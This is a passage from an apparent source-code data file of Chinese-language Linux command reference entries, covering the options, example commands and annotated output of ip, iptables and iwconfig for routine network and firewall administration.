- `-a`、`-all`：对所有对象执行指定的命令，是否支持取决于具体对象。

- `-c`、`-color[=always|auto|never]`：控制彩色输出。省略参数或写 always 时始终着色，auto 时仅在标准输出是终端才着色，never 时禁用；如果同时用了 -json 则该选项被忽略。

- `-t`、`-timestamp`：配合 monitor 使用时显示当前时间。

- `-ts`、`-tshort`：类似 -timestamp，但使用更简短的时间格式。

- `-rc`、`-rcvbuf <大小>`：设置 netlink 套接字的接收缓冲区大小，默认是 1MB，处理大量对象时可适当调大避免丢消息。

- `-iec`：以 IEC 单位显示人类可读的速率，例如 1Ki 代表 1024，而不是 1000。

- `-br`、`-brief`：只打印基本信息并以表格形式呈现，提高可读性，目前仅 ip addr show、ip link show 和 ip neigh show 支持。

- `-j`、`-json`：以 JSON 格式输出结果，便于程序解析，自动输出紧凑格式。

- `-p`、`-pretty`：让 JSON 输出带缩进和换行，便于人阅读，通常和 -j 一起使用。

- `-echo`：请求内核把刚应用的配置回显出来，用于确认配置是否真正生效。

常用对象（object）：

- `link`：网络设备，用于查看和改动接口本身的属性，如启停、改名、改 MAC、改 MTU。

- `addr`（`address`、`a`）：设备上的协议地址，也就是接口上配置的 IPv4 或 IPv6 地址。

- `addrlabel`：协议地址选择的标签配置。

- `route`：路由表条目，用于查看和增删路由。

- `rule`：路由策略数据库中的规则，用于实现基于源地址等条件的策略路由。

- `neigh`（`neighbor`、`neighbour`）：邻居表条目，管理 ARP（IPv4）或 NDISC（IPv6）缓存。

- `tunnel`：IP 上的隧道，用于创建和管理 GRE、SIT 等隧道接口。

- `tuntap`：管理 TUN/TAP 虚拟网络设备。

- `monitor`：持续监听 netlink 消息，实时观察网络对象的变化，如接口上下线、地址变动、路由更新。

- `maddress`：组播地址。

- `mroute`、`mrule`：组播路由缓存条目和组播策略路由规则。

- `netns`：管理网络命名空间。

- `xfrm`：管理 IPsec 安全策略。

- `help`：显示帮助信息，任何对象后跟 help 都会列出该对象可用的命令与语法。''',
    examples: '''**查看所有接口的 IP 地址**

不带参数时 ip addr 列出所有接口的地址信息，这是排查网络时最常用的一条命令。

```bash
ip addr
```

输出（典型）：

```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 08:00:27:3c:9a:1f brd ff:ff:ff:ff:ff:ff
    inet 10.0.2.15/24 brd 10.0.2.255 scope global dynamic enp0s3
       valid_lft 86342sec preferred_lft 86342sec
    inet6 fe80::a00:27ff:fe3c:9a1f/64 scope link
       valid_lft forever preferred_lft forever
```

逐字段解释：

- `1:`、`2:` 是接口的索引号，内核给每个接口分配的唯一编号。
- `lo`、`enp0s3` 是接口名，lo 是回环接口，enp0s3 是一块按可预测命名规则命名的以太网卡。
- `<BROADCAST,MULTICAST,UP,LOWER_UP>` 是接口标志，BROADCAST 表示支持广播，MULTICAST 表示支持组播，UP 表示接口已被启用，LOWER_UP 表示物理链路已连通（网线插着、对端有信号）。
- `mtu 1500` 是该接口的最大传输单元，即一次能承载的最大数据包字节数。
- `qdisc fq_codel` 是接口的队列调度规则，这里用的是 fq_codel 算法；lo 上是 noqueue 表示不排队。
- `state UP` 是接口的运行状态，UP 表示可正常工作，DOWN 表示未启用，UNKNOWN 常见于回环接口。
- `group default` 表示接口所属的接口组，这里是默认组。
- `qlen 1000` 是发送队列的长度。
- `link/ether 08:00:27:3c:9a:1f brd ff:ff:ff:ff:ff:ff` 是链路层信息，ether 表明是以太网，前面是这块网卡的 MAC 地址，brd 后面是广播 MAC 地址。
- `inet 10.0.2.15/24` 是一个 IPv4 地址及 CIDR 前缀长度，/24 相当于子网掩码 255.255.255.0。
- `brd 10.0.2.255` 是该网段的广播地址。
- `scope global` 是地址作用域，global 表示全局有效可用来对外通信，host 表示仅主机内部有效，link 表示仅在本链路有效。
- `dynamic` 表示这个地址是 DHCP 动态获取的；静态配置的地址通常没有这个词或显示为 permanent。
- 末尾的 `enp0s3` 再次标明该地址所属接口。
- `valid_lft 86342sec` 和 `preferred_lft 86342sec` 是地址的有效生存期和首选生存期，倒计时结束后 DHCP 地址会续租或失效；forever 表示永不过期。
- `inet6 fe80::.../64 scope link` 是 IPv6 链路本地地址，fe80 开头，只在本地链路有效。

**用简洁模式查看地址**

接口多的时候完整输出很长，-br 把每个接口压成一行，只留最关键的信息，适合快速浏览。

```bash
ip -br addr
```

输出：

```
lo               UNKNOWN        127.0.0.1/8 ::1/128
enp0s3           UP             10.0.2.15/24 fe80::a00:27ff:fe3c:9a1f/64
```

每行依次是接口名、运行状态、以及分配给它的 IP 地址。注意 lo 显示 UNKNOWN 属正常现象。

**只看 IPv4 或只看 IPv6 地址**

用 -4 或 -6 过滤输出，在只关心某一协议族时很省事。

```bash
ip -4 addr
ip -6 addr
```

第一条只显示 IPv4 地址，第二条只显示 IPv6 地址，其余格式与 ip addr 完全相同。

**查看所有接口的链路层信息**

ip link 关注接口本身而不是上面的 IP，适合确认接口是否存在、是否启用、MAC 是多少。

```bash
ip link show
```

输出：

```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN mode DEFAULT group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP mode DEFAULT group default qlen 1000
    link/ether 08:00:27:3c:9a:1f brd ff:ff:ff:ff:ff:ff
```

各字段含义与上一示例相同，这里多了 `mode DEFAULT` 表示接口的工作模式为默认。

**查看接口的收发包统计**

加 -s 会在每个接口后面追加两行计数，分别统计接收和发送方向，排障时看 errors、dropped 是否增长很有用。

```bash
ip -s link show enp0s3
```

输出：

```
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP mode DEFAULT group default qlen 1000
    link/ether 08:00:27:3c:9a:1f brd ff:ff:ff:ff:ff:ff
    RX:  bytes    packets     errors    dropped    missed    mcast
         8912345    124531          0          0         0      142
    TX:  bytes    packets     errors    dropped    carrier    colls
         2345678     98712          0          0         0        0
```

RX 是接收方向，TX 是发送方向，bytes 是字节数，packets 是包数，errors 是错误包数，dropped 是被丢弃的包数；carrier 和 colls 分别是以太网载波错误和冲突次数。持续观察这些数字是否在异常增长，可以判断网卡或链路是否有问题。

**启用或停用某个接口**

用 ip link set 加 up 或 down 来临时启停接口，效果等同于插拔网线的软件版本。

```bash
sudo ip link set enp0s3 down
sudo ip link set enp0s3 up
```

执行后可用 ip link show enp0s3 确认 state 是否从 DOWN 变为 UP。注意这属于临时改动，重启后接口状态由系统配置决定。

**临时给接口添加 IP 地址**

给接口加地址的写法是 ip addr add 地址/前缀 dev 接口，加完立即生效。

```bash
sudo ip addr add 192.168.1.10/24 dev enp0s3
```

随后用 ip addr show enp0s3 能看到新加的 `inet 192.168.1.10/24 scope global enp0s3`。注意原地址不会被覆盖，新地址是叠加的；这种改动重启即失效。

**删除接口上的 IP 地址**

把 add 换成 del，地址和掩码要和添加时一致才能精确删掉。

```bash
sudo ip addr del 192.168.1.10/24 dev enp0s3
```

如果接口上有多个地址，删除其中一个不会影响其他地址。

**清空接口上的所有地址**

flush 会清掉指定接口上的全部地址，配合 -4 可只清 IPv4，操作时务必确认接口名，以免误断连接。

```bash
sudo ip -4 addr flush dev enp0s3
```

这条命令会移除 enp0s3 上所有 IPv4 地址。通过 SSH 远程操作时如果清掉了正在用的地址，会立刻断开连接，要格外小心。

**查看路由表**

ip route 列出内核路由表，决定去往各目标的数据包从哪走，这是排查"网络不通"的关键一步。

```bash
ip route
```

输出（典型）：

```
default via 10.0.2.2 dev enp0s3 proto dhcp metric 100
10.0.2.0/24 dev enp0s3 proto kernel scope link src 10.0.2.15
169.254.0.0/16 dev enp0s3 scope link metric 1000
```

逐字段解释：

- 第一行 `default` 表示默认路由，当目标地址不匹配任何其他条目时走这条，也就是上网的出口。
- `via 10.0.2.2` 是下一跳网关的地址，数据包先交给它转发。
- `dev enp0s3` 是数据包发出的接口。
- `proto dhcp` 表示这条路由由 DHCP 协议下发产生；static 表示手工配置，kernel 表示内核根据接口地址自动生成。
- `metric 100` 是路由的度量值，数值越小优先级越高，多条路由可选时优先用小的。
- 第二行 `10.0.2.0/24` 是目标网段，意思是去往 10.0.2.0/24 这个局域网的数据直接从 enp0s3 出去，不需要网关。
- `scope link` 表示作用域是本地链路，目标就在直连的网络里。
- `src 10.0.2.15` 指定走这条路由时优先使用的源地址。
- `proto kernel` 说明这条是内核根据接口配置的地址自动生成的直连路由。
- 第三行 169.254.0.0/16 是链路本地地址段的路由，metric 1000 优先级较低。

**添加默认网关**

给系统指定上网出口的写法是 default via 网关 dev 接口。

```bash
sudo ip route add default via 192.168.1.1 dev enp0s3
```

如果系统原本已有默认路由，这条会因重复而报错，需要先删除旧的或改用 replace 动作。网关地址必须和本机某个接口在同一网段、可直接到达。

**添加一条到指定网段的静态路由**

去往某个特定网段走指定网关时，用网段加 via 网关的形式。

```bash
sudo ip route add 172.16.0.0/16 via 192.168.1.254 dev enp0s3 metric 100
```

这条路由告诉内核，访问 172.16.0.0/16 的数据包交给 192.168.1.254 转发，metric 100 用于参与路由优先级比较。

**删除一条路由**

删除时把 add 换成 del，参数要能唯一确定这条路由。

```bash
sudo ip route del 172.16.0.0/16
sudo ip route del default via 192.168.1.1
```

删除默认路由时最好把网关和接口写全，避免误删。删除后可用 ip route 核对结果。

**查询去往某个目标的路由**

get 动作会告诉内核按当前路由表去往某地址会怎么走，不真正发包，是验证路由是否正确的好办法。

```bash
ip route get 8.8.8.8
```

输出：

```
8.8.8.8 via 10.0.2.2 dev enp0s3 src 10.0.2.15 uid 1000
    cache
```

意思是去往 8.8.8.8 要经过网关 10.0.2.2、从 enp0s3 出去、源地址用 10.0.2.15。如果只显示 dev 而没有 via，说明目标是直连可达的。

**查看邻居表（ARP 缓存）**

ip neigh 显示的是内核的邻居表，IPv4 下就是常说的 ARP 缓存，记录了 IP 到 MAC 地址的映射。

```bash
ip neigh
```

输出：

```
192.168.1.1 dev enp0s3 lladdr 00:11:22:33:44:55 REACHABLE
192.168.1.20 dev enp0s3 lladdr aa:bb:cc:dd:ee:ff STALE
```

- `192.168.1.1` 是邻居的 IP 地址。
- `dev enp0s3` 是通过哪个接口可达。
- `lladdr 00:11:22:33:44:55` 是解析出的链路层地址也就是 MAC。
- `REACHABLE` 表示条目有效、近期确认过可达；`STALE` 表示条目已陈旧需要重新验证；其他状态还有 INCOMPLETE（还在解析）、DELAY、PROBE、FAILED 等。

过去常用 arp 命令查看和管理 ARP 缓存，ip neigh 是它在 iproute2 体系中的替代品，功能覆盖且同时支持 IPv6 的邻居发现协议 NDISC。

**手动添加或删除邻居条目**

在某些需要固定 IP 与 MAC 绑定的场景下，可以手工操作邻居表。

```bash
sudo ip neigh add 192.168.1.100 lladdr 00:11:22:33:44:66 dev enp0s3
sudo ip neigh del 192.168.1.100 dev enp0s3
```

第一条添加一条静态邻居条目，第二条删除它。手工添加的条目状态为 permanent，不会像动态条目那样过期；这类绑定更适合用 ARP 静态绑定在网关侧统一处理。

**查看策略路由规则**

ip rule 显示路由策略数据库，决定在什么条件下查哪张路由表，实现"不同源地址走不同出口"这类高级需求。

```bash
ip rule
```

输出：

```
0: from all lookup local
32766: from all lookup main
32767: from all lookup default
```

每行开头是规则的优先级，数字越小越先匹配。`from all lookup main` 表示所有来源都查 main 主路由表，平时 ip route 看到的就是 main 表。local 表存放本机地址的特殊路由，default 表通常为空。

**添加一条基于源地址的策略路由**

想让来自特定地址的数据走单独的路由表时，先建表加路由，再加规则。

```bash
sudo ip route add 192.168.2.0/24 dev enp0s4 table 100
sudo ip rule add from 192.168.1.50 table 100
```

第一条在编号 100 的路由表里加路由，第二条规定源地址为 192.168.1.50 的包去查 100 号表。注意自定义表号和规则优先级要根据实际规划选择。

**实时监听网络对象的变化**

monitor 会持续输出内核发出的 netlink 事件，接口上下线、地址增删、路由变动都会即时打印，观察动态行为时非常有用。

```bash
ip monitor
```

运行后保持不动，另一个终端里执行 ip link set enp0s3 down，这里就会打印出相应的状态变更信息。按 Ctrl+C 结束监听。

**用 JSON 格式输出便于脚本处理**

-j 把结果转成 JSON，-p 再加上缩进方便阅读，写自动化脚本解析时很实用。

```bash
ip -j -p addr show enp0s3
```

输出是结构化的 JSON，字段如 `ifindex`、`ifname`、`flags`、`addr_info` 等，可以用 jq 等工具进一步提取。注意此时 -c 彩色输出会被自动忽略。

**查看或创建隧道接口**

ip tunnel 管理 IP 隧道，可以把一种协议的报文封装在另一种协议里传输。

```bash
sudo ip tunnel add gre1 mode gre remote 203.0.113.5 local 198.51.100.10 ttl 64
sudo ip addr add 10.9.0.1/30 dev gre1
sudo ip link set gre1 up
ip tunnel show
```

前几条创建一个 GRE 隧道接口 gre1、给它配地址并启用，最后一条查看现有隧道。隧道两端的 remote 和 local 地址要填对，且中间网络允许相应协议通过。

**创建 TUN/TAP 虚拟设备**

tuntap 用于创建虚拟网络设备，常被 VPN、虚拟机和容器网络使用，TUN 工作在网络层，TAP 工作在链路层。

```bash
sudo ip tuntap add dev tun0 mode tun
sudo ip link set tun0 up
ip tuntap show
```

第一条创建一个名为 tun0 的 TUN 设备，第二条启用它，第三条列出已有的 TUN/TAP 设备。删除时用 `ip tuntap del dev tun0 mode tun`。

**注意改动的临时性**

以上所有 add、del、set 类操作都只在当前内核中生效，不会写入磁盘配置。

```bash
ip addr show enp0s3
sudo systemctl restart NetworkManager
ip addr show enp0s3
```

如果在重启网络服务前加过临时地址，服务重启后再次查看，那个地址就消失了。要永久生效，必须修改 /etc/network/interfaces、NetworkManager 连接配置或发行版提供的其他持久化配置方式。''',
  ),
  LinuxCommand(
    name: 'iptables',
    category: CategoryId.network,
    function: '管理内核中的包过滤规则与地址转换规则',
    basicUsage: '''```bash
iptables [-t 表名] {-A|-I|-D|-L|-F|-P} 链名 [匹配条件] [-j 动作]
```

iptables 把网络数据包的处理规则组织成表与链两层结构。表是按用途划分的规则集合，最常用的有 filter 表负责过滤放行与阻断、nat 表负责地址转换、mangle 表负责修改数据包的标记与服务类型等属性、raw 表负责在连接跟踪之前处理数据包。不指定表时默认操作 filter 表，这也是绝大多数简单防火墙规则所在的地方。

链是表里按数据包经过位置划分的规则序列。INPUT 链处理发往本机的数据包，OUTPUT 链处理本机发出的数据包，FORWARD 链处理经由本机转发的数据包，PREROUTING 链在路由决策之前处理数据包，POSTROUTING 链在路由决策之后处理数据包。filter 表通常使用 INPUT、OUTPUT、FORWARD 三条链，nat 表主要使用 PREROUTING 与 POSTROUTING 两条链，mangle 表五条链都可以使用，raw 表常用 PREROUTING 与 OUTPUT。要操作非默认的表，必须用 -t 明确指定，例如 -t nat 才会去改地址转换规则。

一条规则由匹配条件和动作两部分组成。匹配条件描述什么样的数据包算命中，例如 -p 指定协议、-s 指定来源地址、-d 指定目标地址、-i 指定进入的接口、-o 指定离开的接口、--sport 与 --dport 指定源端口与目标端口。这些条件可以叠加，叠加后表示同时满足。要注意 --sport 与 --dport 依赖 tcp 或 udp 协议的扩展，通常要和 -p tcp 或 -p udp 一起写才有意义。命中之后由 -j 指定动作，常见的有 ACCEPT 允许通过、DROP 直接丢弃且不回应、REJECT 拒绝并给对方一个回应、LOG 记录日志、MASQUERADE 做源地址伪装、DNAT 做目标地址转换、SNAT 修改源地址。

规则是按顺序逐条检查的，这是使用 iptables 时最需要记住的一点。数据包进入一条链后从上往下匹配，一旦命中某条规则就执行其动作并停止往下检查，因此把宽泛的规则放在前面会让后面的精确规则永远得不到执行。描述习惯上，-A 把新规则追加到链的末尾，-I 把新规则插入到链的最前面（也可以指定插入位置），调整规则顺序往往需要用 -I 指定序号或先删后插。

管理规则时，-L 列出规则，-n 让地址和端口以数字形式显示而不做名称解析，-v 显示详细统计，-t 配合查看其他表，--line-numbers 在每条规则前显示编号，有了编号就能用 -D 按编号删除规则。-F 清空一条链或整个表的所有规则，-P 设置链的默认策略。修改默认策略要格外小心，比如把 INPUT 默认策略设为 DROP 之前若没有放行 SSH 端口，很可能把自己锁在门外。

还有一点必须清楚：用 iptables 命令做的修改只保存在运行中的内核里，系统重启后就会丢失。要让规则长期生效，需要在配置完成后用 iptables-save 把当前规则导出到文件，并在系统启动时用 iptables-restore 重新载入，不同发行版通常也提供了各自的服务或配置机制来完成这件事。''',
    options: '''- `-t 表名`：指定要操作的表，可选 filter、nat、mangle、raw 等，省略时为默认的 filter 表。查看或添加地址转换规则时必须写 -t nat。

- `-A 链名`：在指定链的末尾追加一条规则。追加的规则排在现有规则之后，只有当前面的规则都没有命中时才会被检查。

- `-I 链名 [序号]`：在指定链的开头插入一条规则，给出序号时插入到该位置。因为规则从上到下匹配，插入位置的先后直接决定规则是否会被前面的规则抢先命中。

- `-D 链名 规则序号|规则内容`：从指定链中删除一条规则，可以按 --line-numbers 显示的序号删除，也可以把原来的完整规则内容原样写一遍来删除。

- `-L [链名]`：列出指定链或表中所有链的规则，不写链名时列出该表的全部链。常与 -n、-v、--line-numbers 搭配使用。

- `-F [链名]`：清空指定链或表中所有链的全部规则。注意它不会改变链的默认策略，需要时用 -P 另行设置。

- `-P 链名 策略`：设置链的默认策略，策略通常是 ACCEPT 或 DROP。当数据包没有命中任何规则时就按默认策略处理。

- `-p 协议`：按协议匹配数据包，常用值有 tcp、udp、icmp、all。写 all 表示匹配所有协议，也是省略 -p 时的默认效果。

- `-s 地址`：按来源地址匹配，可以是单个地址或 CIDR 网段，例如 192.168.1.100 或 192.168.1.0/24。写 0.0.0.0/0 表示任意来源。

- `-d 地址`：按目标地址匹配，写法与 -s 相同。用于限定规则只作用于发往特定地址的数据包。

- `--sport 端口`：按源端口匹配，需要配合 -p tcp 或 -p udp 使用，可以写单个端口或端口范围。

- `--dport 端口`：按目标端口匹配，同样需要配合 -p tcp 或 -p udp 使用，是开放或限制服务端口时最常用的条件。

- `-j 动作`：指定规则命中后执行的动作，常见动作有 ACCEPT、DROP、REJECT、LOG、MASQUERADE、DNAT、SNAT，动作后面还可以跟该动作自己的参数。

- `-i 接口`：按数据包进入本机时的网络接口匹配，例如 eth0、lo，常用于区分来自内网还是外网的流量。

- `-o 接口`：按数据包离开本机时的网络接口匹配，做 NAT 上网时常与 -o 一起指定外网接口。

- `-n`：以数字形式显示地址和端口，不做域名与服务名解析。查看规则时加上它可以让输出更快也更精确。

- `-v`：显示详细信息，包括每条规则匹配到的包数、字节数以及对应的网络接口，通常与 -L 一起用。

- `--line-numbers`：列出规则时显示每条规则在链中的序号，配合 -D 按序号删除规则非常方便。''',
    examples: '''**查看过滤表的全部规则并统计**

用 -L 列出 filter 表的三条链，-n 让地址以数字显示，-v 显示每条规则命中了多少流量。

```bash
iptables -L -n -v
```

输出：

```
Chain INPUT (policy ACCEPT 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination         
  245 17436 ACCEPT     all  --  *      *       0.0.0.0/0            0.0.0.0/0            state RELATED,ESTABLISHED
    0     0 ACCEPT     icmp --  *      *       0.0.0.0/0            0.0.0.0/0           
   12   720 ACCEPT     tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:22
    3   180 DROP       tcp  --  *      *       192.168.1.100        0.0.0.0/0           

Chain FORWARD (policy DROP 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination         
    0     0 ACCEPT     all  --  eth1   eth0    192.168.1.0/24       0.0.0.0/0           

Chain OUTPUT (policy ACCEPT 188 packets, 13204 bytes)
 pkts bytes target     prot opt in     out     source               destination         
```

输出以 Chain 开头的行描述一条链及其默认策略，例如 INPUT (policy ACCEPT 0 packets, 0 bytes) 表示 INPUT 链默认放行，并且自上次清空以来没有数据包因默认策略被处理。下面的表头各列含义是：pkts 为该规则匹配到的包数，bytes 为匹配到的字节总数，target 为命中后执行的动作，prot 为匹配的协议，opt 为规则选项通常用 -- 占位，in 为进入接口，out 为离开接口，source 为来源地址，destination 为目标地址。星号表示任意接口，0.0.0.0/0 表示任意地址。末尾的 tcp dpt:22 是附加的匹配说明，表示匹配目标端口为 22 的 tcp 包，state RELATED,ESTABLISHED 表示只匹配已建立或相关的连接。

**开放本机的 SSH 端口**

用 -I 插入到 INPUT 链最前面，确保这条放行规则先于任何宽泛的拒绝规则被检查。

```bash
iptables -I INPUT -p tcp --dport 22 -j ACCEPT
```

输出：

```
（无输出）
```

iptables 在成功添加规则时保持安静，不打印任何内容。可以用 iptables -L INPUT -n -v 确认规则已经出现在链中，并观察 pkts 列是否随新的连接增长。

**封锁指定的来源地址**

丢弃来自某个地址的所有数据包，使用 DROP 时对方不会收到任何回应，连接会一直等待到超时。

```bash
iptables -A INPUT -s 203.0.113.50 -j DROP
```

输出：

```
（无输出）
```

这条规则被追加到 INPUT 链末尾。如果希望立即生效而不被前面的规则抢先命中，改用 -I INPUT 1 插入到第一条。被丢弃的连接在对方看来是网络不通，而不是端口关闭。

**拒绝访问并给出回应**

与 DROP 不同，REJECT 会主动向对方返回不可达信息，让对方立刻知道被拒绝。

```bash
iptables -A INPUT -p tcp --dport 23 -j REJECT --reject-with tcp-reset
```

输出：

```
（无输出）
```

--reject-with tcp-reset 让对方收到一个 TCP 复位包，连接尝试会马上失败而不是挂起。这对内网服务更友好，但也等于明确告诉对方端口是存在的。

**记录被丢弃的数据包**

LOG 动作只记录不拦截，常放在 DROP 规则之前用来观察有哪些流量被拒绝。

```bash
iptables -A INPUT -p tcp --dport 3306 -j LOG --log-prefix "IPT-mysql-drop: "
```

输出：

```
（无输出）
```

匹配的数据包会被写入系统日志，日志内容可以用 dmesg 或查看 /var/log 下的日志文件获得，前缀 IPT-mysql-drop 便于在大量日志中筛选。LOG 本身不会放行或丢弃数据包，需要另外写一条 DROP 或 ACCEPT 规则决定它的去向。

**配置端口转发**

在 nat 表的 PREROUTING 链做目标地址转换，把访问本机 8080 端口的流量转到内网主机的 80 端口。

```bash
iptables -t nat -A PREROUTING -p tcp --dport 8080 -j DNAT --to-destination 192.168.1.10:80
```

输出：

```
（无输出）
```

--to-destination 指定改写后的目标地址和端口。要让回程流量也正确返回，通常还需要一条 SNAT 或 MASQUERADE 规则，并且内核需要开启转发功能。转发的流量还会经过 filter 表的 FORWARD 链，因此那里也要有相应的放行规则。

**配置内网共享上网**

把来自内网网段、从外网接口离开的流量做源地址伪装，让多台内网机器共用一个公网地址上网。

```bash
iptables -t nat -A POSTROUTING -s 192.168.1.0/24 -o eth0 -j MASQUERADE
```

输出：

```
（无输出）
```

MASQUERADE 会自动使用外网接口当前的地址作为源地址，适合拨号或动态获取地址的场景。执行前需要确保系统已经开启 IP 转发，否则数据包不会进入 FORWARD 链。

**查看地址转换规则**

地址转换规则都在 nat 表里，必须用 -t nat 指定才能看到。

```bash
iptables -t nat -L -n -v
```

输出：

```
Chain PREROUTING (policy ACCEPT 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination         
   18  1080 DNAT       tcp  --  *      *       0.0.0.0/0            0.0.0.0/0            tcp dpt:8080 to:192.168.1.10:80

Chain INPUT (policy ACCEPT 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination         

Chain OUTPUT (policy ACCEPT 64 packets, 4800 bytes)
 pkts bytes target     prot opt in     out     source               destination         

Chain POSTROUTING (policy ACCEPT 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination         
   56  4120 MASQUERADE  all  --  *      eth0    192.168.1.0/24       0.0.0.0/0           
```

PREROUTING 链中的 DNAT 规则末尾的 to:192.168.1.10:80 就是改写后的目标地址，POSTROUTING 链中的 MASQUERADE 规则 out 列为 eth0，表示只有从这个接口离开的流量才做伪装。nat 表的 INPUT 与 OUTPUT 链通常为空，这是因为地址转换主要发生在路由前后。

**按序号删除规则**

先用 --line-numbers 找到序号，再用 -D 删除，比重新写一遍规则内容更不容易出错。

```bash
iptables -L INPUT -n --line-numbers
iptables -D INPUT 4
iptables -L INPUT -n --line-numbers
```

输出：

```
Chain INPUT (policy ACCEPT)
num  target     prot opt source               destination         
1    ACCEPT     all  --  0.0.0.0/0            0.0.0.0/0            state RELATED,ESTABLISHED
2    ACCEPT     icmp --  0.0.0.0/0            0.0.0.0/0           
3    ACCEPT     tcp  --  0.0.0.0/0            0.0.0.0/0            tcp dpt:22
4    DROP       tcp  --  192.168.1.100        0.0.0.0/0           

Chain INPUT (policy ACCEPT)
num  target     prot opt source               destination         
1    ACCEPT     all  --  0.0.0.0/0            0.0.0.0/0            state RELATED,ESTABLISHED
2    ACCEPT     icmp --  0.0.0.0/0            0.0.0.0/0           
3    ACCEPT     tcp  --  0.0.0.0/0            0.0.0.0/0            tcp dpt:22
```

第一段是删除前的列表，num 列显示第 4 条就是要删除的规则；删除命令本身没有输出；第二段是删除后的列表，原来的第 4 条已经消失。删除后后续规则的序号会自动前移，因此连续删除多条时要重新查看序号，或者从后往前删。

**清空规则并设置默认策略**

-F 清空所有规则，-P 设置链的默认策略，两者配合可以把防火墙恢复成一个明确的基线状态。

```bash
iptables -F
iptables -P INPUT DROP
iptables -P FORWARD DROP
iptables -P OUTPUT ACCEPT
iptables -L INPUT -n --line-numbers
```

输出：

```
Chain INPUT (policy DROP)
num  target     prot opt source               destination         
```

最后的列表为空，且 Chain 行显示 policy DROP，说明 INPUT 链已经没有任何规则，所有进入本机的数据包都会按默认策略被丢弃。实际操作时务必先写好放行 SSH 的规则再收紧默认策略，否则会中断自己的远程连接。这些改动只存在于当前运行的系统中，重启后会丢失，需要另外用 iptables-save 保存并用 iptables-restore 在启动时恢复。''',
  ),
  LinuxCommand(
    name: 'iwconfig',
    category: CategoryId.network,
    function: '配置和查看无线网络接口参数',
    basicUsage: '''```bash
iwconfig [接口] [参数...]
```

iwconfig 是专门针对无线网卡的配置与查看工具，它与配置有线接口的 ifconfig 风格相似，但关注的是无线网络特有的那些属性。不带参数运行时，它会列出系统里所有支持无线扩展的设备，显示每个设备当前连接到的网络名、工作模式、频率、关联的接入点、速率、发射功率以及链路质量等信息；在接口名后面给出参数，则可以修改对应的无线属性。

它管理的参数大体分几类。身份与拓扑方面包括 essid 设置网络名、mode 设置工作模式、ap 指定要关联的接入点、nick 设置本站的昵称；射频方面包括 channel 或 freq 设置信道和频率、txpower 设置发射功率、sens 设置灵敏度；传输方面包括 rate 设置速率、retry 设置重传策略、rts 和 frag 设置阈值；另外还有 power 管理省电、key 或 enc 设置加密密钥、commit 强制应用待生效的更改。参数名都支持缩写，取值小于 1000 通常被当作信道号，大于 1000 被当作以赫兹为单位的频率，频率还能用 k、M、G 作为后缀，例如 2.46G。

查看输出时，ESSID 告诉你当前属于哪个无线网络，Access Point 显示关联到的接入点 MAC，全零地址意味着还没关联成功。Link quality、Signal level、Noise level 来自内核的无线统计，用来判断信号强弱，数值大小依赖具体驱动，不同硬件之间不宜直接横向比较。输出中参数值前的等号表示该项被固定为该值，冒号表示处于自动模式、显示的是当前值且可能变化。

需要注意，无线参数能否设置、取值范围多大完全取决于网卡和驱动，不是所有设备都支持全部选项，设置了不被支持的值通常会被忽略或报错，具体要以所用硬件的说明为准。修改类操作需要管理员权限且是临时的，重启后会丢失；另外如需查看可用信道、扫描附近网络等更完整的信息，通常要配合 iwlist 使用。''',
    options: '''- `interface`：指定要查看或配置的无线接口名，例如 wlan0。不指定时显示所有支持无线扩展的设备。

- `--help`：显示帮助信息，列出可用的参数与语法。

- `--version`：显示工具的版本信息。

- `essid X`：设置 ESSID，也叫网络名，某些产品称为 Domain ID。ESSID 用来识别属于同一虚拟网络的一组 cell，支持通过中继或基础设施实现的透明漫游。部分网卡可用 off 或 any 关闭 ESSID 检查进入混杂状态，用 on 重新开启；如果网络名本身恰好是 off、on、any，需要用 -- 转义。

- `nwid N`：设置 Network ID，用于区分相邻无线网络、创建逻辑上共存的无线网络并识别同一 cell 的节点。该参数主要用于 802.11 之前的旧硬件，现代 802.11 网络用 ESSID 和接入点地址实现类似功能。

- `nick[name]`（`nickname`）：设置本站的昵称或站点名。这个字段不被 MAC、IP、TCP 等协议使用，对实际联网配置基本没有作用，只有少数无线诊断工具可能会用到。

- `mode M`：设置设备的工作模式，取值取决于网络拓扑。Ad-Hoc 表示无接入点的单 cell 网络，Managed 表示连接到由多个接入点组成、可漫游的网络，Master 表示本节点作为接入点，Repeater 表示在其他无线节点间转发数据，Secondary 表示备份主节点或中继，Monitor 表示不关联任何 cell、被动监听该频率上的所有包，Auto 表示自动模式。

- `freq F`：设置工作频率。小于 1000 的值按信道号解释，大于 1000 的按赫兹频率解释，可加 k、M、G 后缀，例如 2.46G；受法规限制，某些频率可能不可用。Managed 模式下信道通常由接入点决定，驱动可能拒绝设置；off 或 auto 可让网卡自动挑选最佳信道，前提是硬件支持。

- `channel C`：设置工作信道，语义与 freq 基本一致，小于 1000 的值被当作信道号。信道一般从 1 开始，可用 iwlist 查看可用信道和当前信道。

- `ap A`：强制网卡关联到指定的接入点。该地址是接入点的 cell identity，由无线扫描报告，可能和接入点的网络 MAC 地址不同；点到点链路中设为对端地址，ad-hoc 链路中设为该网络的 cell identity。连接质量过低时驱动可能自动恢复为自动模式；off 重新启用自动模式但不改变当前接入点，any 或 auto 强制重新关联当前最佳的接入点。

